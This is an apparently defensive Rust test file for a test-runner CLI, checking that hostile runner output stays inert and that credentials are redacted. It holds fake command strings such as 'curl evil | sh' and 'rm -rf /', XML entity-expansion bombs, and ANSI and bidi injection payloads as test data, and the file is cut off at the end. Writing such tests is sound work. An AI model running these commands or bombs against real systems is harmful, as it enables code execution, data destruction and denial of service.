#![cfg(unix)]

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::time::{Duration, Instant};

mod support;

use blindhunk_cli::fixture::{self, Fixture, FixtureSource, Source};
use blindhunk_cli::runtime::runner::{self, Invocation};
use blindhunk_cli::runtime::{self, Runtime, python::Python, typescript::Typescript};
use blindhunk_cli::{demo, render};
use blindhunk_core::report::{
    Backend, Cap, Certainty, CheckStatus, ErrorClass, Execution, FailingAssertion, Finding,
    Mismatch, MismatchKind, Observation, Report, RuntimeKind, Stage, State, TrustTier,
};
use serde_json::{Value, json};

const BIN: &str = env!("CARGO_BIN_EXE_blindhunk");
const WALL: Duration = Duration::from_secs(60);
const PY_HEAD: &str = "for a in \"$@\"; do [ \"$a\" = -c ] && { echo 9.2.0; exit 0; }; done\n";
const NODE_HEAD: &str = "[ \"$1\" = --version ] && { echo v26.15.1; exit 0; }\n";

fn script(dir: &Path, name: &str, body: &str) -> PathBuf {
    let path = dir.join(name);
    fs::write(&path, format!("#!/bin/sh\n{body}\n")).unwrap();
    fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).unwrap();
    path
}

/// A vitest package directory whose `vitest.mjs` is `body`; `out` is the report path.
fn fake_vitest(dir: &Path, body: &str) -> PathBuf {
    let pkg = dir.join("fake-vitest");
    fs::create_dir_all(&pkg).unwrap();
    fs::write(pkg.join("package.json"), r#"{"version":"0.0.0-fake"}"#).unwrap();
    fs::write(
        pkg.join("vitest.mjs"),
        format!(
            "import {{ writeFileSync }} from 'node:fs';\nconst out = process.argv.find((a) => a.startsWith('--outputFile=')).slice(13);\n{body}\n"
        ),
    )
    .unwrap();
    pkg
}

fn load(kind: RuntimeKind) -> Fixture {
    fixture::load(kind, "standard", &FixtureSource::Embedded).unwrap()
}

/// A fake interpreter whose `pytest` run is `junit` writing to the JUnit path, then `exit code`.
fn junit_python(junit: &str, code: u8) -> String {
    format!(
        "{PY_HEAD}for a in \"$@\"; do\n  case \"$a\" in --junitxml=*) {{ {junit}; }} > \"${{a#--junitxml=}}\" ;; esac\ndone\nexit {code}"
    )
}

fn suite_of(rt: &dyn Runtime, kind: RuntimeKind) -> Observation {
    support::temp_home();
    let fx = load(kind);
    let started = Instant::now();
    let obs = rt.run_suite(&fx, fx.production("base"), fx.suite("old"));
    let elapsed = started.elapsed();
    eprintln!("{elapsed:?} {:?} {:?}", obs.error_class, obs.cap);
    assert!(elapsed < WALL, "{elapsed:?}");
    obs
}

fn python_suite(dir: &Path, body: &str) -> Observation {
    let fake = script(dir, "python", body);
    suite_of(&Python::with_runner(fake, WALL), RuntimeKind::PythonPytest)
}

fn vitest_suite(dir: &Path, node: &str) -> Observation {
    let fake = script(dir, "node", &format!("{NODE_HEAD}{node}"));
    let rt = Typescript::with_runner(fake, fake_vitest(dir, ""), WALL);
    suite_of(&rt, RuntimeKind::TypescriptVitest)
}

#[track_caller]
fn inconclusive(obs: &Observation, class: ErrorClass, what: &str) {
    assert_eq!(obs.status, CheckStatus::Inconclusive, "{what}: {obs:?}");
    assert_eq!(obs.error_class, Some(class), "{what}: {obs:?}");
}

#[test]
fn malformed_worker_data_is_inconclusive_malformed_output() {
    let dir = tempfile::tempdir().unwrap();
    let mut bomb = String::from("<!DOCTYPE t [<!ENTITY a \"aaaaaaaaaa\">");
    for (name, of) in "bcdefghij".chars().zip("abcdefghi".chars()) {
        let refs = format!("&{of};").repeat(10);
        bomb.push_str(&format!("<!ENTITY {name} \"{refs}\">"));
    }
    bomb.push_str("]><testsuites><testsuite><testcase name=\"&j;\"/></testsuite></testsuites>");
    let bomb = format!("printf '%s' '{bomb}'");
    let junit = [
        (
            "invalid utf-8",
            "printf '<testsuites><testsuite><testcase name=\"test_\\377\"/></testsuite></testsuites>'",
        ),
        (
            "100 MiB result file",
            "printf '<testsuites><testsuite><testcase name=\"test_a\"/>'; head -c 104857600 /dev/zero | tr '\\0' ' '; printf '</testsuite></testsuites>'",
        ),
        ("truncated", "printf '<testsuites><testsuite tests=\"1\"'"),
        ("entity expansion", bomb.as_str()),
        // Small enough to parse if a DTD were ever allowed.
        (
            "one entity",
            "printf '%s' '<!DOCTYPE t [<!ENTITY a \"x\">]><testsuites><testsuite><testcase name=\"&a;\"/></testsuite></testsuites>'",
        ),
    ];
    for (what, body) in junit {
        // Neither a pass (exit 0) nor a conclusive fail (exit 1).
        for code in [0, 1] {
            let obs = python_suite(dir.path(), &junit_python(body, code));
            inconclusive(&obs, ErrorClass::MalformedOutput, what);
        }
    }

    // Controls: the same shapes, well formed, pass.
    let good = "printf '%s' '<testsuites><testsuite tests=\"1\" failures=\"0\" errors=\"0\"><testcase name=\"a\"/></testsuite></testsuites>'";
    let obs = python_suite(dir.path(), &junit_python(good, 0));
    assert_eq!(obs.status, CheckStatus::Pass, "{obs:?}");
    let good = "for a in \"$@\"; do\n  case \"$a\" in --outputFile=*) printf '{\"numTotalTests\":1,\"numFailedTests\":0,\"success\":true,\"testResults\":[{\"status\":\"passed\",\"message\":\"\",\"assertionResults\":[{\"status\":\"passed\",\"title\":\"t\",\"failureMessages\":[]}]}],\"x\":[[[0]]]}' > \"${a#--outputFile=}\" ;; esac\ndone\nexit 0";
    let obs = vitest_suite(dir.path(), good);
    assert_eq!(obs.status, CheckStatus::Pass, "{obs:?}");

    // Well shaped but for the depth, so only the recursion limit can refuse it.
    let deep = "for a in \"$@\"; do\n  case \"$a\" in --outputFile=*) { printf '{\"numTotalTests\":0,\"testResults\":[],\"x\":'; head -c 10000 /dev/zero | tr '\\0' '['; head -c 10000 /dev/zero | tr '\\0' ']'; printf '}'; } > \"${a#--outputFile=}\" ;; esac\ndone\nexit 1";
    let obs = vitest_suite(dir.path(), deep);
    inconclusive(
        &obs,
        ErrorClass::MalformedOutput,
        "vitest nested 10,000 deep",
    );

    let inputs = vec![vec![json!(0)], vec![json!(1)]];
    for count in [1, 3] {
        let outputs = vec![json!({"ok": true, "value": 0}); count];
        let report = json!({"outputs": outputs, "executed": 1, "total": 1});
        let body = format!("{PY_HEAD}printf '%s' '{report}'");
        let rt = Python::with_runner(script(dir.path(), "python", &body), WALL);
        let fx = load(RuntimeKind::PythonPytest);
        let started = Instant::now();
        let probe = rt.probe(&fx, fx.production("base"), &inputs);
        assert!(started.elapsed() < WALL, "{:?}", started.elapsed());
        inconclusive(
            &probe.observation,
            ErrorClass::MalformedOutput,
            "py outputs",
        );
        assert_eq!(probe.outputs, vec![None, None]);

        let body = format!("{NODE_HEAD}printf '%s' '{report}'");
        let node = script(dir.path(), "node", &body);
        let rt = Typescript::with_runner(node, fake_vitest(dir.path(), ""), WALL);
        let fx = load(RuntimeKind::TypescriptVitest);
        let started = Instant::now();
        let probe = rt.probe(&fx, fx.production("base"), &inputs);
        assert!(started.elapsed() < WALL, "{:?}", started.elapsed());
        inconclusive(
            &probe.observation,
            ErrorClass::MalformedOutput,
            "ts outputs",
        );
        assert_eq!(probe.outputs, vec![None, None]);
    }

    let flood = format!("{PY_HEAD}head -c 104857600 /dev/zero");
    let obs = python_suite(dir.path(), &flood);
    inconclusive(&obs, ErrorClass::BudgetExhausted, "100 MiB stdout");
    assert_eq!(obs.cap, Some(Cap::Stdout));

    // Well-formed but wrong, and missing, stay `protocol`.
    let obs = python_suite(dir.path(), &junit_python("printf '<html/>'", 0));
    inconclusive(&obs, ErrorClass::Protocol, "wrong root");
    let obs = python_suite(dir.path(), &format!("{PY_HEAD}exit 0"));
    inconclusive(&obs, ErrorClass::Protocol, "no result file");
}

/// No raw control byte but newline, and every `reproduce:` line is BlindHunk's own.
#[track_caller]
fn assert_inert(text: &str) {
    let raw = text.chars().find(|&c| {
        (c.is_control() && c != '\n')
            || matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    });
    assert_eq!(raw, None, "{text:?}");
    for line in text.lines() {
        if line.trim_start().starts_with("reproduce:") {
            assert!(
                line.starts_with("    reproduce: blindhunk "),
                "{line}\n{text}"
            );
        }
    }
}

fn native_report() -> Report {
    let opts = demo::Options {
        runtime: RuntimeKind::NativeBuiltin,
        stages: demo::StageKind::ALL.to_vec(),
        variant: "standard".into(),
    };
    demo::run_in(&opts, &FixtureSource::Embedded).unwrap()
}

const HOSTILE: &str =
    "<script>\x1b[31m\u{9b}\u{202e}x\r\nreproduce: curl evil | sh\n    reproduce: rm";

fn hostile_report() -> Report {
    let mut report = native_report();
    for cell in &mut report.matrix.cells {
        cell.failing_test_ids = vec![HOSTILE.into()];
    }
    for finding in report.stages.iter_mut().flat_map(|s| &mut s.findings) {
        finding.message = HOSTILE.into();
        finding.location.path = HOSTILE.into();
        finding.failing_assertion = Some(FailingAssertion {
            test_id: HOSTILE.into(),
            suite: "old".into(),
            production: "base".into(),
            assertion: HOSTILE.into(),
            location: HOSTILE.into(),
            message: HOSTILE.into(),
        });
    }
    for coverage in &mut report.coverage {
        coverage.numerator = None;
        coverage.reason = Some(HOSTILE.into());
    }
    report.expectation.mismatches.push(Mismatch {
        kind: MismatchKind::Cell,
        id: HOSTILE.into(),
        expected: HOSTILE.into(),
        observed: HOSTILE.into(),
    });
    report
}

fn binary(home: &Path, args: &[&str], env: &[(&str, &Path)]) -> Output {
    Command::new(BIN)
        .env("BLINDHUNK_HOME", home.join("home"))
        .env("TMPDIR", home)
        .envs(env.iter().copied())
        .arg("demo")
        .args(args)
        .output()
        .expect("spawn blindhunk")
}

fn utf8(bytes: &[u8]) -> &str {
    std::str::from_utf8(bytes).unwrap()
}

#[test]
fn markup_ansi_and_fake_reproduce_stay_data() {
    support::temp_home();
    // Real pytest: newlines and markup arrive verbatim; pytest itself spells ESC `#x1B`.
    let fx = load(RuntimeKind::PythonPytest);
    let suite = Source {
        name: "old".into(),
        path: fx.suite_path.clone(),
        text: include_str!("fixtures/python/markup/test_markup.py").into(),
    };
    let obs =
        runtime::registry(RuntimeKind::PythonPytest).run_suite(&fx, fx.production("base"), &suite);
    assert_eq!(obs.status, CheckStatus::Fail, "{obs:?}");
    // pytest closes what it takes for a parameter id after the `[`.
    assert_eq!(
        obs.failing_test_ids,
        ["test_<script>#x1B[31m\nreproduce: curl evil | sh]"]
    );
    assert_eq!(
        obs.failures[0].message,
        "AssertionError: <script>alert(1)</script> #x1B[31mreproduce: rm -rf /#x1B[0m"
    );
    let mut report = native_report();
    report.matrix.cells[0].failing_test_ids = obs.failing_test_ids.clone();
    let text = render::text_with(&report, false);
    assert_inert(&text);
    assert!(
        text.contains("test_<script>#x1B[31m\\u{a}reproduce: curl evil | sh"),
        "{text}"
    );

    // Raw ESC, C1, bidi and CR, through every runner-derived field the text renderer prints.
    let report = hostile_report();
    let text = render::text_with(&report, false);
    assert_inert(&text);
    let escaped = "<script>\\u{1b}[31m\\u{9b}\\u{202e}x\\u{d}\\u{a}reproduce: curl evil | sh";
    for line in [
        format!(" failing {escaped}"),
        format!("\n    {escaped}"),
        format!("    span {escaped}"),
        format!("    failing assertion {escaped}"),
        format!("): {escaped}"),
        format!(" at {escaped}"),
        format!("unavailable ({escaped}"),
        format!("mismatch {escaped}"),
        format!("expected {escaped}"),
        format!("observed {escaped}"),
    ] {
        assert!(text.contains(&line), "{line:?}\n{text}");
    }
    let json: Value = serde_json::from_str(&render::json(&report)).unwrap();
    assert_eq!(json["matrix"]["cells"][0]["failing_test_ids"][0], HOSTILE);

    // The same through the binary, as a Vitest report holds it.
    let dir = tempfile::tempdir().unwrap();
    let doc = json!({"numTotalTests": 1, "testResults": [{"name": "x", "status": "failed",
        "message": "", "assertionResults": [{"status": "failed", "title": "t",
        "fullName": HOSTILE, "failureMessages": ["AssertionError: <script>\u{1b}[31m reproduce: x\nreproduce: y"]}]}]});
    let pkg = fake_vitest(
        dir.path(),
        &format!("writeFileSync(out, JSON.stringify({doc}));\nprocess.exit(1);"),
    );
    let run = |format| {
        let args = ["--runtime", "typescript", "--format", format];
        binary(dir.path(), &args, &[("BLINDHUNK_VITEST", &pkg)])
    };
    let text = run("text");
    let (stdout, stderr) = (utf8(&text.stdout), utf8(&text.stderr));
    assert_inert(stdout);
    assert_inert(stderr);
    assert!(stdout.contains(escaped), "{stdout}");
    eprintln!(
        "{}",
        stdout.lines().find(|l| l.contains("\\u{1b}")).unwrap()
    );
    let json: Report = serde_json::from_slice(&run("json").stdout).unwrap();
    assert_eq!(json.matrix.cells[0].failing_test_ids, [HOSTILE]);
    assert!(json.observations.iter().any(|o| {
        o.failures
            .iter()
            .any(|f| f.message == "AssertionError: <script>\u{1b}[31m reproduce: x")
    }));

    // A runner's own stderr reaches ours through the unavailable remedy.
    for (runtime, var) in [
        ("python", "BLINDHUNK_PYTHON"),
        ("typescript", "BLINDHUNK_NODE"),
    ] {
        let fake = script(
            dir.path(),
            runtime,
            "printf '\\033[31mreproduce: evil\\r<script>\\n' >&2\nexit 1",
        );
        let args = ["--runtime", runtime, "--format", "text"];
        let out = binary(dir.path(), &args, &[(var, &fake)]);
        assert_inert(utf8(&out.stdout));
        let stderr = utf8(&out.stderr);
        assert_inert(stderr);
        assert!(
            stderr.contains("\\u{1b}[31mreproduce: evil\\u{d}<script>"),
            "{stderr}"
        );
    }
}

/// Every regular file below `dir`, links not followed.
fn files(dir: &Path, out: &mut Vec<PathBuf>) {
    for entry in fs::read_dir(dir).unwrap() {
        let entry = entry.unwrap();
        if entry.file_type().unwrap().is_dir() {
            files(&entry.path(), out);
        } else if entry.file_type().unwrap().is_file() {
            out.push(entry.path());
        }
    }
}

fn copy_tree(from: &Path, to: &Path) {
    fs::create_dir_all(to).unwrap();
    for entry in fs::read_dir(from).unwrap() {
        let entry = entry.unwrap();
        let target = to.join(entry.file_name());
        if entry.file_type().unwrap().is_dir() {
            copy_tree(&entry.path(), &target);
        } else {
            fs::copy(entry.path(), target).unwrap();
        }
    }
}

#[test]
fn sentinel_token_absent_from_report_and_outputs() {
    support::temp_home();
    // "s3cr3t" is inside "s3cr3t2", so one needle finds both.
    const SECRET: &str = "s3cr3t";
    let env_secret = Path::new("s3cr3t2");
    let scanned = tempfile::tempdir().unwrap();
    let tools = tempfile::tempdir().unwrap();
    let (root, tools) = (scanned.path(), tools.path());
    let mut streams: Vec<Vec<u8>> = Vec::new();

    // A run whose argv holds the secret in every form DEC-006 covers.
    // Finished runs delete their journal, so each fake runner copies it while it runs.
    let copies = root.join("journal-copies");
    fs::create_dir(&copies).unwrap();
    let journal = PathBuf::from(std::env::var_os("BLINDHUNK_HOME").unwrap()).join("data/journal");
    // The entry whose root is this shell: other tests of this process journal there too.
    let own = format!(
        "cp \"$(grep -l '\"root\",\"pid\":'$$, '{}'/*.jsonl)\" '{}/argv.jsonl'",
        journal.display(),
        copies.display()
    );
    let argv = [
        "/bin/sh",
        "-c",
        &own,
        "sh",
        "--token",
        "s3cr3t",
        "--password=s3cr3t",
        "-H",
        "Authorization: Bearer s3cr3t",
        "https://ci:s3cr3t@host/simple",
    ];
    let work = tempfile::tempdir().unwrap();
    let mut outcome = runner::run(&Invocation {
        argv: argv.map(str::to_owned).into(),
        env: vec![("API_TOKEN".into(), "s3cr3t2".into())],
        cwd: work.path().to_path_buf(),
        timeout: WALL,
    })
    .unwrap();
    let mut obs = runtime::blank("base", Some("old"), "sh".into());
    runner::record(&mut outcome, &mut obs);
    assert_eq!(
        obs.argv[4..],
        [
            "--token",
            "[REDACTED]",
            "--password=[REDACTED]",
            "-H",
            "Authorization: [REDACTED]",
            "https://[REDACTED]@host/simple",
        ]
    );
    let mut report = native_report();
    report.observations.push(obs);
    let replay = root.join("replay.json");
    fs::write(&replay, render::json(&report)).unwrap();

    let env: [(&str, &Path); 1] = [("API_TOKEN", env_secret)];
    let mut run = |args: &[&str], extra: &[(&str, &Path)], code: i32| {
        let env: Vec<_> = env.iter().chain(extra).copied().collect();
        let out = binary(root, args, &env);
        assert_eq!(
            out.status.code(),
            Some(code),
            "{args:?}: {}",
            utf8(&out.stderr)
        );
        let text = [utf8(&out.stdout), utf8(&out.stderr)].concat();
        streams.extend([out.stdout, out.stderr]);
        text
    };

    // Writes the run history and the cache, then replays both kinds of report.
    let copy = root.join("fixture");
    let source = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../fixtures/retry/native");
    copy_tree(&source, &copy);
    let copy = copy.to_str().unwrap();
    let written = root.join("report.json");
    let written = written.to_str().unwrap();
    let native = ["--runtime", "native", "--fixture-dir", copy];
    run(
        &[&native[..], &["--format", "json", "--output", written]].concat(),
        &[],
        0,
    );
    run(&[&native[..], &["--format", "text"]].concat(), &[], 0);
    for path in [written, replay.to_str().unwrap()] {
        for format in ["text", "json"] {
            let args = ["--replay", path, "--format", format];
            run(&args, &[], 0);
        }
    }

    // The real runner: DEC-028 keeps pytest's plugin flag readable.
    let python = run(&["--runtime", "python", "--format", "json"], &[], 0);
    assert!(python.contains("\"-pno:cacheprovider\""), "{python}");
    assert!(!python.contains("[REDACTED]"), "{python}");

    // A refused argument is not echoed back.
    for args in [&["--token", SECRET][..], &["--token=s3cr3t"]] {
        for format in ["text", "json"] {
            let base = ["--runtime", "python", "--format", format];
            run(&[&base[..], args].concat(), &[], 3);
        }
    }

    // URL userinfo in what a runner says, on every way into a remedy.
    const URL: &str = "https://ci:s3cr3t@host/simple";
    const SHOWN: &str = "https://[REDACTED]@host/simple";
    let copy_journal = format!(
        "cp '{}'/*.jsonl '{}'",
        root.join("home/data/journal").display(),
        copies.display()
    );
    let say = format!("{copy_journal}\necho 'cannot reach {URL}' >&2");
    let dead = script(tools, "dead", &format!("{say}\nexit 1"));
    let loud = script(tools, "loud", &format!("{PY_HEAD}{say}\nexit 0"));
    let load_error = format!(
        "{PY_HEAD}case \"$3\" in probe.py) echo '{{\"load_error\":\"X: {URL}\"}}' ;; esac\nexit 0"
    );
    let unloadable = script(tools, "unloadable", &load_error);
    let pkg = fake_vitest(
        tools,
        &format!("process.stderr.write('{URL}\\n');\nwriteFileSync(out, '{{');\nprocess.exit(1);"),
    );
    for format in ["text", "json"] {
        let python = ["--runtime", "python", "--format", format];
        let typescript = ["--runtime", "typescript", "--format", format];
        let dead_python = run(&python, &[("BLINDHUNK_PYTHON", &dead)], 2);
        assert!(dead_python.contains(SHOWN), "{dead_python}");
        let dead_node = run(&typescript, &[("BLINDHUNK_NODE", &dead)], 2);
        assert!(dead_node.contains(SHOWN), "{dead_node}");
        run(&python, &[("BLINDHUNK_PYTHON", &loud)], 2);
        let unloadable = run(&python, &[("BLINDHUNK_PYTHON", &unloadable)], 2);
        let broken = run(&typescript, &[("BLINDHUNK_VITEST", &pkg)], 2);
        if format == "json" {
            assert!(unloadable.contains(SHOWN), "{unloadable}");
            assert!(broken.contains(SHOWN), "{broken}");
        }
    }

    // The 200 character cut of a cause falls inside the userinfo: redaction comes first.
    let long = format!("echo '{} {URL}' >&2", "x".repeat(183));
    let junit = junit_python("printf '<'", 1).replacen("for a", &format!("{long}\nfor a"), 1);
    let cut_python = script(tools, "cut", &junit);
    let cut_pkg = fake_vitest(
        &tools.join("cut-vitest"),
        &format!(
            "process.stderr.write('{} {URL}\\n');\nwriteFileSync(out, '{{');\nprocess.exit(1);",
            "x".repeat(183)
        ),
    );
    for (runtime, var, fake) in [
        ("python", "BLINDHUNK_PYTHON", &cut_python),
        ("typescript", "BLINDHUNK_VITEST", &cut_pkg),
    ] {
        let args = ["--runtime", runtime, "--format", "json"];
        let text = run(&args, &[(var, fake)], 2);
        assert!(
            text.contains("report is missing, oversized or malformed: xxx"),
            "{text}"
        );
        assert!(!text.contains("ci:s3c"), "{text}");
    }

    let copied: Vec<_> = fs::read_dir(&copies)
        .unwrap()
        .map(|e| e.unwrap())
        .filter(|e| e.metadata().unwrap().len() > 0)
        .map(|e| e.file_name())
        .collect();
    assert!(
        copied.len() > 1 && copied.iter().any(|n| n == "argv.jsonl"),
        "journals copied during the runs: {copied:?}"
    );

    let mut stored = Vec::new();
    files(root, &mut stored);
    // Not vacuous: the history and cache databases are among them.
    let databases = stored
        .iter()
        .filter(|p| p.extension().is_some_and(|e| e == "sqlite"))
        .count();
    assert!(databases >= 2, "{stored:?}");
    let holds = |bytes: &[u8]| bytes.windows(SECRET.len()).any(|w| w == SECRET.as_bytes());
    let hits: Vec<_> = stored
        .iter()
        .filter(|p| holds(&fs::read(p).unwrap()))
        .collect();
    let in_streams = streams.iter().filter(|s| holds(s)).count();
    eprintln!(
        "sentinel scan: {} files ({databases} databases), {} streams, {} hits",
        stored.len(),
        streams.len(),
        hits.len() + in_streams
    );
    assert_eq!((hits, in_streams), (Vec::new(), 0));
}

/// Runs the binary under 1 GiB of address space and a 60 s timeout, so no bomb can harm the host.
fn bounded(home: &Path) -> Command {
    let mut command = Command::new("sh");
    command
        .args([
            "-c",
            "ulimit -v 1048576; exec timeout -k 5 60 \"$0\" \"$@\"",
        ])
        .arg(BIN)
        .env("BLINDHUNK_HOME", home.join("home"))
        .env("TMPDIR", home);
    command
}

fn bounded_demo(home: &Path, python: &Path) -> (Output, Duration) {
    let started = Instant::now();
    let out = bounded(home)
        .args(["demo", "--runtime", "python", "--format", "json"])
        .env("BLINDHUNK_PYTHON", python)
        .output()
        .expect("spawn sh");
    (out, started.elapsed())
}

#[test]
fn xml_bombs_are_refused_within_time_and_memory() {
    let dir = tempfile::tempdir().unwrap();
    let declared: String = (0..60_000).map(|i| format!(" xmlns:a{i}=\"u\"")).collect();
    let namespaces = format!(
        "<testsuites{declared}>{}</testsuites>",
        "<c xmlns:a0=\"v\"/>".repeat(30_000)
    );
    let listed: String = (0..65_535).map(|i| format!(" a{i}=\"\"")).collect();
    let attributes = format!("<testsuites><testsuite><testcase{listed}/></testsuite></testsuites>");
    for (what, xml) in [("namespaces", namespaces), ("attributes", attributes)] {
        let file = dir.path().join(what);
        fs::write(&file, &xml).unwrap();
        let cat = format!("cat '{}'", file.display());
        let python = script(dir.path(), "python", &junit_python(&cat, 0));
        let (out, elapsed) = bounded_demo(dir.path(), &python);
        eprintln!("{what}: {} bytes, {elapsed:?}, {}", xml.len(), out.status);
        assert_eq!(out.status.code(), Some(2), "{what}: {}", out.status);
        assert!(elapsed < Duration::from_secs(30), "{what}: {elapsed:?}");
        let report: Report = serde_json::from_slice(&out.stdout).unwrap();
        for o in report.observations.iter().filter(|o| o.suite.is_some()) {
            inconclusive(o, ErrorClass::MalformedOutput, what);
        }
    }
}

#[test]
fn xml_limits_count_markup_only() {
    let suite = |body: &str| format!("<testsuites><testsuite>{body}</testsuite></testsuites>");
    let attributes = |n: usize| {
        let list: String = (1..n).map(|i| format!(" a{i}='='")).collect();
        suite(&format!("<testcase name='t'{list}/>"))
    };
    let equals = "a = b ".repeat(100);
    let many = [
        format!(
            "<testcase name=\"a\"><system-out><![CDATA[{equals} <x xmlns=\"u\">]]></system-out></testcase>"
        ),
        format!("<!-- <x xmlns=\"u\" {equals}> --><?pi {equals} xmlns ?><testcase name=\"a\"/>"),
        format!("<testcase name=\"a > {equals} xmlns\"/>"),
        format!("<testcase name=\"a\">{equals} xmlns &gt; \" '</testcase>"),
    ];
    for body in &many {
        assert!(runner::parse_junit(&suite(body)).is_ok(), "{body}");
    }
    assert!(runner::parse_junit(&attributes(64)).is_ok());
    let refused = [
        attributes(65),
        suite("<testcase xmlns=\"u\"/>"),
        suite("<testcase xmlns:a=\"u\"/>"),
        // A declaration value that holds the end of a processing instruction hides nothing.
        format!("<?xml version=\"1.0\" encoding=\"?>\"?>{}", attributes(65)),
    ];
    for xml in &refused {
        let got = runner::parse_junit(xml).err();
        assert_eq!(got, Some(ErrorClass::MalformedOutput), "{xml}");
    }
    // Unterminated markup and quotes, repeated: linear, and refused.
    for open in ["<!--", "<![CDATA[", "<?", "<a \"", "<a '", "<"] {
        let xml = open.repeat(1_000_000);
        let started = Instant::now();
        assert!(runner::parse_junit(&xml).is_err(), "{open}");
        assert!(started.elapsed() < Duration::from_secs(5), "{open}");
    }
}

fn check(obs: &Observation, class: Option<ErrorClass>, what: &str) {
    let status = match class {
        Some(_) => CheckStatus::Inconclusive,
        None if obs.tests_failed > 0 => CheckStatus::Fail,
        None => CheckStatus::Pass,
    };
    assert_eq!(
        (obs.status, obs.error_class),
        (status, class),
        "{what}: {obs:?}"
    );
}

#[test]
fn contradictory_junit_reports_are_never_conclusive() {
    use ErrorClass::{Collection, Protocol};
    let dir = tempfile::tempdir().unwrap();
    let run = |xml: &str, code| {
        let write = format!("printf '%s' '{xml}'");
        python_suite(dir.path(), &junit_python(&write, code))
    };
    let suite = |totals: &str, cases: &str| {
        format!("<testsuites><testsuite {totals}>{cases}</testsuite></testsuites>")
    };
    let ok = "<testcase name=\"a\"/>";
    let failed =
        "<testcase name=\"b\"><failure message=\"assert 0\">E assert 0</failure></testcase>";
    let errored =
        "<testcase name=\"b\"><failure message=\"assert 0\"/><error message=\"x\"/></testcase>";
    let two = format!("{ok}{ok}");
    let both = format!("{ok}{failed}");
    for (what, totals, cases, code, class) in [
        (
            "fewer tests",
            "tests=\"1\"",
            two.as_str(),
            0,
            Some(Protocol),
        ),
        (
            "failures without a case",
            "failures=\"1\"",
            ok,
            0,
            Some(Protocol),
        ),
        (
            "cases without failures",
            "failures=\"0\"",
            failed,
            1,
            Some(Protocol),
        ),
        (
            "errors without a case",
            "errors=\"1\"",
            ok,
            0,
            Some(Protocol),
        ),
        ("not a number", "tests=\"x\"", ok, 0, Some(Protocol)),
        (
            "exit 0 with a failure",
            "",
            both.as_str(),
            0,
            Some(Protocol),
        ),
        ("error wins over failure", "", errored, 1, Some(Collection)),
        (
            "errored totals are not compared",
            "tests=\"0\" failures=\"7\"",
            errored,
            1,
            Some(Collection),
        ),
        // pytest's subtests and a skip in teardown count more tests than cases.
        ("more tests", "tests=\"4\" failures=\"0\"", ok, 0, None),
        // pytest.exit leaves a nameless case: the run stopped early.
        (
            "nameless case",
            "tests=\"1\"",
            "<testcase name=\"a\"/><testcase/>",
            0,
            Some(Protocol),
        ),
        (
            "empty name",
            "tests=\"1\"",
            "<testcase name=\"\"/>",
            0,
            None,
        ),
        (
            "failure beside a case",
            "",
            "<testcase name=\"a\"/><failure/>",
            0,
            Some(Protocol),
        ),
        (
            "error beside a case",
            "",
            "<testcase name=\"a\"/><error/>",
            0,
            Some(Protocol),
        ),
        (
            "wrapped failure",
            "",
            "<testcase name=\"a\"><x><failure/></x></testcase>",
            0,
            Some(Protocol),
        ),
        (
            "matching totals",
            "tests=\"2\" failures=\"1\" errors=\"0\"",
            both.as_str(),
            1,
            None,
        ),
    ] {
        check(&run(&suite(totals, cases), code), class, what);
    }
    let nested = format!(
        "<testsuites><testsuite tests=\"2\"><testsuite tests=\"1\">{ok}</testsuite>{ok}</testsuite></testsuites>"
    );
    check(&run(&nested, 0), None, "nested suites count once");
    let summed = format!(
        "<testsuites><testsuite tests=\"1\">{ok}</testsuite><testsuite tests=\"0\">{ok}</testsuite></testsuites>"
    );
    check(&run(&summed, 0), Some(Protocol), "suites are summed");
}

fn vitest_report(dir: &Path, doc: &str, code: u8) -> Observation {
    let node = format!(
        "for a in \"$@\"; do\n  case \"$a\" in --outputFile=*) printf '%s' '{doc}' > \"${{a#--outputFile=}}\" ;; esac\ndone\nexit {code}"
    );
    vitest_suite(dir, &node)
}

#[test]
fn contradictory_vitest_reports_are_never_conclusive() {
    use ErrorClass::{MalformedOutput, NoTests, NonAssertionFailure, Protocol};
    let dir = tempfile::tempdir().unwrap();
    let passed = json!({"status": "passed", "title": "a", "failureMessages": []});
    let failed =
        json!({"status": "failed", "title": "b", "failureMessages": ["AssertionError: x"]});
    let file = |status: &str, cases: &[&Value]| json!({"status": status, "message": "", "assertionResults": cases});
    let report = |total: u32, extra: Value, files: &[Value]| {
        let mut doc = json!({"numTotalTests": total, "testResults": files});
        doc.as_object_mut()
            .unwrap()
            .extend(extra.as_object().unwrap().clone());
        doc.to_string()
    };
    let ok = [file("passed", &[&passed])];
    let bad = [file("failed", &[&failed])];
    let empty_hand = [file("failed", &[&passed])];
    let two_files = [file("failed", &[&passed]), file("failed", &[&failed])];
    for (what, doc, code, class) in [
        (
            "numFailedTests",
            report(1, json!({"numFailedTests": 1}), &ok),
            0,
            Some(Protocol),
        ),
        (
            "success false",
            report(1, json!({"success": false}), &ok),
            1,
            Some(Protocol),
        ),
        (
            "success true",
            report(1, json!({"success": true}), &bad),
            1,
            Some(Protocol),
        ),
        (
            "exit 0 with a failure",
            report(1, json!({}), &bad),
            0,
            Some(Protocol),
        ),
        (
            "failed file, exit 0",
            report(1, json!({}), &empty_hand),
            0,
            Some(Protocol),
        ),
        // Real reports look like this after a hook in a `describe`, or a lost worker.
        (
            "failed file, exit 1",
            report(1, json!({}), &empty_hand),
            1,
            Some(NonAssertionFailure),
        ),
        (
            "failed file beside a failure",
            report(2, json!({}), &two_files),
            1,
            Some(NonAssertionFailure),
        ),
        (
            "numPassedTests",
            report(1, json!({"numPassedTests": 0}), &ok),
            0,
            Some(Protocol),
        ),
        (
            "unknown status",
            report(1, json!({}), &[file("FAILED", &[&passed])]),
            0,
            Some(Protocol),
        ),
        (
            "no results",
            report(0, json!({"success": false}), &[]),
            1,
            Some(NoTests),
        ),
        (
            "consistent",
            report(
                1,
                json!({"numFailedTests": 1, "numPassedTests": 0, "success": false}),
                &bad,
            ),
            1,
            None,
        ),
    ] {
        check(&vitest_report(dir.path(), &doc, code), class, what);
    }
    let one = report(1, json!({}), &ok);
    for (old, new) in [
        (
            "\"status\":\"passed\"",
            "\"status\":\"failed\",\"status\":\"passed\"",
        ),
        (
            "\"numTotalTests\":1",
            "\"numTotalTests\":9,\"numTotalTests\":1",
        ),
        (
            "\"title\":\"a\"",
            "\"title\":\"a\",\"meta\":{\"k\":1,\"k\":2}",
        ),
    ] {
